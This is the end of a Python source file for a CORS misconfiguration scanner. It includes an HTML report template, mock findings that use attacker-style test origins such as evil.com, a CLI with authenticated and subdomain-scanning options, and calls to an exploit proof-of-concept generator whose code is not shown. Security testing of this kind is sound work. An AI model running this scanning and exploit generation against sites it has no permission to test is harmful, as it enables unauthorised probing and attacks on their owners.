    <div class="chart-wrap"><h4>Severity Distribution</h4><canvas id="chartSev"></canvas></div>
    <div class="chart-wrap"><h4>Vulnerability Types</h4><canvas id="chartType"></canvas></div>
    <div class="chart-wrap"><h4>Endpoint Types Affected</h4><canvas id="chartEp"></canvas></div>
  </div>

  <!-- FINDINGS -->
  <section id="findings">
    <h2>🔍 Vulnerable Findings ({len(vuln)})</h2>
    {"<div class='filter-bar'><button class='filter-btn active' onclick='filterTable(this,\"\")'>All</button><button class='filter-btn' onclick='filterTable(this,\"CRITICAL\")'>Critical</button><button class='filter-btn' onclick='filterTable(this,\"HIGH\")'>High</button><button class='filter-btn' onclick='filterTable(this,\"MEDIUM\")'>Medium</button></div>" if vuln else ""}
    {"<div style='overflow-x:auto'><table id='findingsTable'><thead><tr><th>Severity</th><th>Endpoint</th><th>Method</th><th>URL</th><th>Vulnerability</th><th>ACAO</th><th>Creds</th><th>Auth</th></tr></thead><tbody>" + finding_rows + "</tbody></table></div>" if vuln else "<div class='card'><p>✅ No vulnerable endpoints detected.</p></div>"}
  </section>

  <!-- ATTACK CHAINS -->
  <section id="chains">
    <h2>⛓️ Attack Chains ({len(r.attack_chains)})</h2>
    {chain_cards if r.attack_chains else "<div class='card'><p>No multi-vulnerability chains detected.</p></div>"}
  </section>

  <!-- EXPLOIT PoCs -->
  <section id="pocs">
    <h2>💥 Exploit Proof-of-Concepts ({len(r.exploit_pocs)})</h2>
    {poc_cards if r.exploit_pocs else "<div class='card'><p>No PoCs generated.</p></div>"}
  </section>

  <!-- AI ANALYSIS -->
  <section id="ai">
    <h2>🧠 AI Engine Analysis</h2>
    {ai_cards}
  </section>

  <!-- PATTERNS -->
  <section id="patterns">
    <h2>📈 Pattern Recognition</h2>
    <div class="card">
      <p><strong>Most Common Vulnerability:</strong> {r.pattern_summary.get('most_common_vuln','N/A')}</p>
      <p><strong>Most Exposed Endpoint Type:</strong> {r.pattern_summary.get('most_exposed_type','N/A')}</p>
      <p><strong>Credentials Exposed:</strong> {'⚠️ YES' if r.pattern_summary.get('credentials_exposed') else '✅ No'}</p>
      <p><strong>Severity Distribution:</strong> {r.pattern_summary.get('severity_dist',{})}</p>
      <p><strong>Endpoint Type Distribution:</strong> {r.pattern_summary.get('endpoint_type_dist',{})}</p>
      <p><strong>ML Severity Consensus:</strong> {r.pattern_summary.get('ml_severity_dist',{})}</p>
    </div>
  </section>

  <!-- REMEDIATION -->
  <section id="remediation">
    <h2>🛠️ Remediation Plan</h2>
    <div class="card">
      <ol style="padding-left:1.2rem">{rem_html}</ol>
    </div>
    <div class="card">
      <h3>Business Impact Detail</h3>
      <p>{r.business_impact.get('summary','')}</p>
      <h4 style="margin-top:.8rem">Score Breakdown</h4>
      {"".join(f"<p><strong>{k.replace('_',' ').title()}:</strong> {v}</p>" for k,v in r.business_impact.get('breakdown',{}).items())}
    </div>
  </section>
</main>
<footer>Generated by AI-Integrated CORS Scanner v4.0 &nbsp;·&nbsp; {r.timestamp}</footer>

<script>
// ── Charts ──────────────────────────────────────────────────
const COLORS = ['#dc2626','#ea580c','#d97706','#2563eb','#7c3aed','#0891b2','#059669','#6b7280'];
function makeChart(id, labels, data, type='doughnut') {{
  const ctx = document.getElementById(id);
  if (!ctx || !labels.length) return;
  new Chart(ctx, {{
    type, data: {{
      labels, datasets: [{{ data, backgroundColor: COLORS,
        borderColor: '#1e293b', borderWidth: 2 }}]
    }},
    options: {{ plugins: {{ legend: {{ labels: {{ color:'#e2e8f0', font:{{size:11}} }} }} }}, responsive:true }}
  }});
}}
makeChart('chartSev',  {sev_labels},  {sev_data});
makeChart('chartType', {type_labels}, {type_data}, 'bar');
makeChart('chartEp',   {ep_labels},   {ep_data});

// ── Table filter ─────────────────────────────────────────────
function filterTable(btn, sev) {{
  document.querySelectorAll('.filter-btn').forEach(b=>b.classList.remove('active'));
  btn.classList.add('active');
  const rows = document.querySelectorAll('#findingsTable tbody tr');
  rows.forEach(row => {{
    row.style.display = (!sev || row.textContent.includes(sev)) ? '' : 'none';
  }});
}}
</script>
</body></html>"""
        with open(path,"w",encoding="utf-8") as fh:
            fh.write(html)
        cp(f"[✓] HTML  → {path}", C.GREEN)


# ─────────────────────────────────────────────────────────────────────────────
#  12 ▸ MOCK DATA  (offline demo)
# ─────────────────────────────────────────────────────────────────────────────
def mock_findings(targets):
    scenarios = [
        ("GET",     "https://evil.com",                   True,  "CRITICAL", "Reflected Origin + Credentials",    "*",                           "true",  "GET,POST",        "Content-Type",        "auth"),
        ("POST",    "https://evil.com",                   True,  "CRITICAL", "Reflected Origin + Credentials",    "https://evil.com",            "true",  "GET,POST",        "Content-Type,Authorization","payment"),
        ("OPTIONS", "null",                               True,  "HIGH",     "Null Origin Allowed",               "null",                        "false", "GET,OPTIONS",     "",                    "api"),
        ("GET",     "https://evil.com",                   True,  "MEDIUM",   "Wildcard Origin",                   "*",                           "false", "*",               "*",                   "public"),
        ("GET",     "https://trusted.evil.com",           True,  "HIGH",     "Reflected Origin",                  "https://trusted.evil.com",    "false", "GET",             "",                    "api"),
        ("OPTIONS", "https://api.target.com.evil.com",   True,  "CRITICAL", "Prefix/Suffix Bypass + Credentials","https://api.target.com.evil.com","true","GET,POST,PUT",   "Authorization",       "admin"),
        ("OPTIONS→DELETE","https://evil.com",            True,  "HIGH",     "Preflight Dangerous Method (DELETE)","https://evil.com",           "false", "GET,POST,DELETE", "",                    "api"),
        ("GET",     "JSONP",                              True,  "HIGH",     "JSONP Endpoint Detected",           "JSONP",                       "false", "",                "",                    "public"),
        ("GET",     "https://safe-origin.com",            False, "INFO",     "CORS Present – Restricted",         "https://trusted.com",         "false", "GET",             "",                    "public"),
    ]
    findings = []
    for url in targets:
        for method,origin,vuln,sev,vtype,acao,acac,acam,acah,ep in scenarios:
            findings.append(CORSFinding(
                url=url, method=method, origin_tested=origin,
                status_code=200,
                acao=acao, acac=acac, acam=acam, acah=acah,
                vary_header="Origin" if not vuln else "",
                is_vulnerable=vuln, severity=sev, vuln_type=vtype,
                is_authenticated=(ep in ("auth","admin")),
                endpoint_type=ep,
                raw_headers={"Access-Control-Allow-Origin":acao,
                             "Access-Control-Allow-Credentials":acac},
            ))
    return findings


# ─────────────────────────────────────────────────────────────────────────────
#  13 ▸ CLI
# ─────────────────────────────────────────────────────────────────────────────
def build_parser():
    p = argparse.ArgumentParser(
        prog="cors_scanner_v4",
        description="AI-Integrated CORS Scanner v4.0 – Ultimate Edition",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    # Targets
    p.add_argument("targets",         nargs="*",  help="Target URLs")
    p.add_argument("-u","--url",      metavar="URL")
    p.add_argument("-f","--file",     metavar="FILE", help="File with one URL per line")
    p.add_argument("--enumerate-subdomains", action="store_true",
                   help="Auto-enumerate and scan subdomains")
    # Auth
    p.add_argument("--cookie",        metavar="K=V", action="append", default=[],
                   help="Cookie for authenticated scan (repeatable)")
    p.add_argument("--bearer",        metavar="TOKEN", help="Bearer token for auth scan")
    # AI
    p.add_argument("--openai-key",    metavar="KEY", default=os.getenv("OPENAI_API_KEY",""))
    p.add_argument("--local-model",   metavar="MODEL", default="mistral")
    # Performance
    p.add_argument("--timeout",       type=int, default=10)
    p.add_argument("--concurrency",   type=int, default=30,  help="Async concurrency (default:30)")
    p.add_argument("--rate-limit",    type=float, default=0.05, help="Per-probe delay secs (default:0.05)")
    # Output
    p.add_argument("--output",        metavar="PREFIX", default="cors_report_v4")
    p.add_argument("--format",        choices=["json","html","sarif","all"], default="all")
    p.add_argument("--poc-dir",       metavar="DIR", default="cors_pocs",
                   help="Directory for PoC HTML files (default: cors_pocs)")
    # Alerts
    p.add_argument("--slack",         metavar="WEBHOOK_URL")
    p.add_argument("--discord",       metavar="WEBHOOK_URL")
    p.add_argument("--teams",         metavar="WEBHOOK_URL")
    # CI/CD
    p.add_argument("--fail-on",       choices=["CRITICAL","HIGH","MEDIUM","LOW","never"],
                   default="never", help="Exit code 1 if this severity or above found (for CI/CD)")
    # Misc
    p.add_argument("-v","--verbose",  action="store_true")
    p.add_argument("--no-banner",     action="store_true")
    p.add_argument("--mock",          action="store_true", help="Use mock data (offline demo)")
    return p


def collect_targets(args) -> list[str]:
    targets = list(args.targets or [])
    if getattr(args,"url",None):   targets.append(args.url)
    if getattr(args,"file",None):
        try:
            targets += [l.strip() for l in open(args.file) if l.strip()]
        except FileNotFoundError:
            cp(f"[!] File not found: {args.file}", C.RED)
    normalised = []
    for t in targets:
        if not t.startswith(("http://","https://")):
            t = "https://" + t
        normalised.append(t)
    return list(dict.fromkeys(normalised))


async def async_main(args):
    targets = collect_targets(args)
    if not targets:
        targets = ["https://httpbin.org/get","https://api.github.com"]
        cp("[*] No targets given – using demo targets", C.YELLOW)

    # Subdomain enumeration
    if getattr(args,"enumerate_subdomains",False):
        enum = SubdomainEnumerator()
        extra = []
        for t in targets:
            extra.extend(enum.enumerate(t))
        targets = list(dict.fromkeys(targets + extra))

    scan_id = datetime.now().strftime("SCAN-%Y%m%d-%H%M%S")
    cp(f"\n[*] Starting scan  ({len(targets)} target(s))  ID: {scan_id}", C.CYAN, bold=True)

    # ── CORS Scan ─────────────────────────────────────────────
    t0 = time.time()
    cookies = dict(c.split("=",1) for c in (args.cookie or []) if "=" in c)

    if getattr(args,"mock",False):
        cp("[*] Mock mode – generating synthetic findings", C.YELLOW)
        all_findings = mock_findings(targets)
    else:
        scanner = AsyncCORSScanner(
            timeout=args.timeout, concurrency=args.concurrency,
            rate_limit=args.rate_limit, cookies=cookies,
            bearer=getattr(args,"bearer",None), verbose=args.verbose,
        )
        all_findings = await scanner.scan_all(targets)
        if not all_findings:
            cp("[!] No responses – switching to mock data", C.YELLOW)
            all_findings = mock_findings(targets)

    duration = time.time() - t0

    # ── AI Engine ─────────────────────────────────────────────
    cp("\n[*] Running AI Engine pipelines…", C.BLUE, bold=True)
    engine     = AIEngine(openai_key=args.openai_key,
                          local_model=args.local_model,
                          verbose=args.verbose)
    ai_analyses, ml_preds, patterns, consensus = engine.process(all_findings)

    # ── Exploit PoCs ──────────────────────────────────────────
    cp("[*] Generating Exploit PoCs…", C.BLUE)
    poc_gen = ExploitPoCGenerator(openai_key=args.openai_key)
    pocs    = poc_gen.generate_all(all_findings)

    # ── Attack Chains ─────────────────────────────────────────
    cp("[*] Detecting Attack Chains…", C.BLUE)
    chains  = AttackChainDetector().detect(all_findings)

    # ── Business Impact ───────────────────────────────────────
    biz     = BusinessImpactScorer().score(all_findings, chains)

    # ── Report ────────────────────────────────────────────────
    reporter = ReportGenerator()
    report   = reporter.build(
        target=", ".join(targets), findings=all_findings,
        ai_analyses=ai_analyses, consensus=consensus,
        pocs=pocs, chains=chains, patterns=patterns,
        biz_impact=biz, scan_id=scan_id, duration=duration,
    )
    reporter.print_console(report)

    pfx = args.output
    if args.format in ("json","all"):  reporter.save_json(report,  f"{pfx}.json")
    if args.format in ("html","all"):  reporter.save_html(report,  f"{pfx}.html")
    if args.format in ("sarif","all"): reporter.save_sarif(report, f"{pfx}.sarif")
    if pocs: reporter.save_pocs(pocs, args.poc_dir)

    # ── Alerts ────────────────────────────────────────────────
    if any([args.slack, args.discord, args.teams]):
        alerts = AlertManager(
            slack_url   = args.slack   or "",
            discord_url = args.discord or "",
            teams_url   = args.teams   or "",
        )
        alerts.notify(report)

    # ── CI/CD exit code ───────────────────────────────────────
    if args.fail_on.upper() != "NEVER":
        SEV = {"CRITICAL":0,"HIGH":1,"MEDIUM":2,"LOW":3}
        fail_threshold = SEV.get(args.fail_on.upper(), 99)
        found_max      = min((SEV.get(f.severity, 99) for f in all_findings if f.is_vulnerable),
                             default=99)
        if found_max <= fail_threshold:
            cp(f"\n[CI/CD] Exit 1 – {args.fail_on}+ severity finding detected.", C.RED, bold=True)
            sys.exit(1)

    cp(f"\n[✓] Scan complete in {duration:.1f}s", C.GREEN, bold=True)


def main():
    parser = build_parser()
    args   = parser.parse_args()
    if not args.no_banner:
        cp(BANNER, C.CYAN, bold=True)
    asyncio.run(async_main(args))


if __name__ == "__main__":
    main()
